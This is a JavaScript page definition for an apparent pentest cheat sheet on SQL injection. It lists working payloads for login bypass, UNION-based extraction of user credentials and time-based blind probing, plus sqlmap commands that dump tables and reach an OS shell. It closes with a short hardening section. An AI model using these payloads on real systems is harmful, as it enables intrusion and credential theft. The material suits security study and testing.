import { h2, h3, h4, p, cmd, code, note } from '../../lib.mjs';

export default {
  slug: 'web_attack/sql_injection',
  title: 'SQL Injection',
  eyebrow: 'sqlmap -u ... --batch',
  lead: 'Manipulate the SQL a backend query builds from your input — to bypass auth, read data, or (sometimes) reach the OS.',
  body: [
    h2('Detect'),
    p('Send characters that break out of the string/expression context and watch for errors, changed output, or timing differences.'),
    code("'   \"   `   ')   '))   -- -   #", 'payload'),
    p('Boolean differential — same endpoint, two inputs, different responses means injectable:'),
    code("id=1 AND 1=1   →  normal\nid=1 AND 1=2   →  different", 'text'),

    h2('Auth bypass'),
    p('Classic login form tautologies (comment out the password check):'),
    code("' OR 1=1-- -\nadmin'-- -\n' OR '1'='1", 'payload'),

    h2('UNION-based extraction'),
    p('1) Find the column count (increment until it errors / stops changing):'),
    code("' ORDER BY 1-- -   ... ' ORDER BY N-- -", 'payload'),
    p('2) Find which columns reflect:'),
    code("' UNION SELECT 1,2,3-- -", 'payload'),
    p('3) Pull data from the schema (MySQL example):'),
    code("' UNION SELECT 1,table_name,3 FROM information_schema.tables-- -\n' UNION SELECT 1,column_name,3 FROM information_schema.columns WHERE table_name='users'-- -\n' UNION SELECT 1,concat(user,0x3a,password),3 FROM users-- -", 'sql'),

    h2('Useful probes by DB'),
    h4('Version'),
    code("MySQL/MSSQL:  @@version\nPostgres:     version()\nOracle:       SELECT banner FROM v$version", 'sql'),
    h4('Blind — time based'),
    code("MySQL:     ' AND SLEEP(5)-- -\nPostgres:  '; SELECT pg_sleep(5)-- -\nMSSQL:     '; WAITFOR DELAY '0:0:5'-- -", 'payload'),

    h2('sqlmap'),
    p('Save a request from Burp to a file, then let sqlmap work it:'),
    cmd('sqlmap -r request.txt --batch --level 5 --risk 3'),
    cmd('sqlmap -r request.txt --batch --dbs', { note: 'list databases' }),
    cmd('sqlmap -r request.txt --batch -D <db> --tables'),
    cmd('sqlmap -r request.txt --batch -D <db> -T users --dump'),
    cmd('sqlmap -u "http://$target_ip/item?id=1" -p id --batch', { note: 'GET param' }),
    note('`--os-shell` / `--sql-shell` can give command or query execution when the DB and privileges allow it (e.g. MSSQL `xp_cmdshell`, Postgres `COPY ... PROGRAM`).'),

    h2('Hardening (for the blue side)'),
    p('Use parameterised queries / prepared statements, least-privilege DB accounts, and allow-list input validation. String concatenation of user input into SQL is the root cause.'),
  ],
};
